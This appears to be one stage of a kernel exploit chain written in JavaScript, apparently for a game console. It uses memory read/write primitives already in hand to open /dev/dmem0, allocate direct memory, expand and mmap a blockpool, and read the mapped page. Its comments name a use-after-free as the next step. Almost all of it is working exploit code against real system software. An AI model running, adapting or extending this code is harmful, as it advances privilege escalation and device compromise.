// Finding 1 — F1-A bring-up: full DMEM->blockpool->mmap pipeline in one chain.
//
// All gates now individually console-proven: /dev/dmem0 opens (fd), DMEM allocate
// 0xc0288011 returns a physOffset (0x2027a00000 last run), blockpool_open works, and the
// expand 0xc020a801 only ever failed for an EMPTY container. This chains them:
//   open dmem0 -> allocate 2MiB DMEM into the process container (0xc0288011)
//   -> blockpool_open(0) -> expand the pool from that container (0xc020a801)
//   -> re-query free (0x4010a802): must now be >= 0x20 blocks
//   -> mmap(0,0x200000,0x33,MAP_SHARED,bp_fd,0): must return a canonical base (not -1)
//   -> (guarded) read64(base): mmap success implies the page is committed+backed, so this
//      proves CPU-readability. Only runs if base is canonical, so it cannot fault.
// A canonical base + a successful read == the Finding-1 substrate (a CPU-mapped 64KiB
// DMEM-backed blockpool page) is live. Writability + the split/unmap UAF are the next step.
//
// alloc and expand are coupled ONLY through the shared process container (no phys field in
// the expand struct). Non-destructive: allocations/mappings are process-local + reversible.
//
// Swap over payload.js. Fallbacks: bp_alloc.js, bp_expand.js, bp_query.js, payload.f12.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_MMAP = 0x1dd;
const SYS_BLOCKPOOL_OPEN = 0x28d;
const DMEM_ALLOC_MAIN = 0xc0288011n;
const BP_EXPAND = 0xc020a801n;
const BP_QUERY = 0x4010a802n;
// O_RDWR, O_NONBLOCK, MAP_SHARED from core.js — do not redeclare.
const PROT_33 = 0x33; // CPU R/W (0x3) + GPU R/W (0x30) — mandatory for blockpool fo_mmap
const N = 0x200000n; // 2 MiB
const GPUVA_HI = 0x5000000000n;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dmem0';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const ab = malloc(0x28); // DMEM allocate struct
  for (let i = 0; i < 0x28; i += 8) write64(ab + i, 0n);
  write64(ab + 0x08, GPUVA_HI); // searchEnd (ignored for 0xc0288011)
  write64(ab + 0x10, N); // len
  write64(ab + 0x18, N); // alignment
  write32(ab + 0x20, 0); // memoryType WB_ONION

  const xp = malloc(0x20); // blockpool expand struct
  for (let i = 0; i < 0x20; i += 8) write64(xp + i, 0n);
  write64(xp + 0x00, N); // size (free += size>>16)
  write64(xp + 0x10, GPUVA_HI); // gpuva_hi window

  const qb = malloc(0x10); // free-count query out
  for (let i = 0; i < 0x10; i += 8) write64(qb + i, 0n);

  const dopen = poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]);
  const alloc = poc_syscall(SYS_IOCTL, [0, DMEM_ALLOC_MAIN, ab]);
  const bopen = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  const expand = poc_syscall(SYS_IOCTL, [0, BP_EXPAND, xp]);
  const fquery = poc_syscall(SYS_IOCTL, [0, BP_QUERY, qb]);
  const mm = poc_syscall(SYS_MMAP, [0, N, PROT_33, MAP_SHARED, 0, 0]);

  dopen.forward = [{ to: alloc, arg: 0 }]; // dmem fd -> alloc arg0
  bopen.forward = [
    { to: expand, arg: 0 }, // bp fd -> expand arg0
    { to: fquery, arg: 0 }, // bp fd -> query arg0
    { to: mm, arg: 4 }, // bp fd -> mmap arg4 (fd)
  ];

  // slots: 0 getpid, 1 dopen, 2 alloc, 3 bopen, 4 expand, 5 fquery, 6 mmap
  st = {
    dopen: 1, alloc: 2, bopen: 3, expand: 4, fquery: 5, mmap: 6,
    ab_off: ab - backing, qb_off: qb - backing,
  };
  return [dopen, alloc, bopen, expand, fquery, mm];
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}
function res64(i) {
  const lo = stage_view.getUint32(RESULT_OFF + i * 8, true) >>> 0;
  const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true) >>> 0;
  return (BigInt(hi) << 32n) | BigInt(lo);
}
function u64_off(off) {
  const lo = stage_view.getUint32(off, true) >>> 0;
  const hi = stage_view.getUint32(off + 4, true) >>> 0;
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!st) {
    beacon('BPB', 'state missing');
    flush_beacons();
    return;
  }
  const dfd = res32(st.dopen);
  const ar = res32(st.alloc);
  const phys = u64_off(st.ab_off + 0x00);
  const bfd = res32(st.bopen);
  const er = res32(st.expand);
  const qr = res32(st.fquery);
  const free2 = stage_view.getUint32(st.qb_off + 0x0, true) >>> 0;
  const free1 = stage_view.getUint32(st.qb_off + 0x4, true) >>> 0;
  const total = free1 + free2;
  const base = res64(st.mmap);

  beacon('BPB', `dmem_fd=${dfd} alloc_ret=${ar} phys=0x${phys.toString(16)} bp_fd=${bfd} expand_ret=${er}`);
  beacon('BPB', `query_ret=${qr} free_blocks=${total} mmap_base=0x${base.toString(16)}`);
  flush_beacons();

  const canonical = base !== 0n && base !== 0xffffffffffffffffn && base >> 48n === 0n;
  if (!canonical) {
    beacon('BPB', `verdict: mmap FAILED (base=0x${base.toString(16)}); expand_ret=${er} free=${total} — chain stops before any read`);
    flush_beacons();
    return;
  }

  // mmap succeeded -> the 2 MiB window is committed from pool blocks. Read the first page
  // via the AAR to prove it is CPU-readable (safe: a successful blockpool mmap is backed).
  let q0, q1;
  try {
    q0 = read64(base);
    q1 = read64(base + 0x8n);
  } catch (e) {
    beacon('BPB', `read64(base) threw: ${String((e && e.message) || e).slice(0, 50)} — mapped but not CPU-readable`);
    flush_beacons();
    return;
  }
  beacon('BPB', `page[0]=0x${q0.toString(16)} page[8]=0x${q1.toString(16)}`);
  beacon('BPB', `verdict: F1 SUBSTRATE LIVE — DMEM->blockpool->mmap(0x33) base=0x${base.toString(16)} CPU-readable; next: writability + split/unmap UAF`);
  flush_beacons();
}
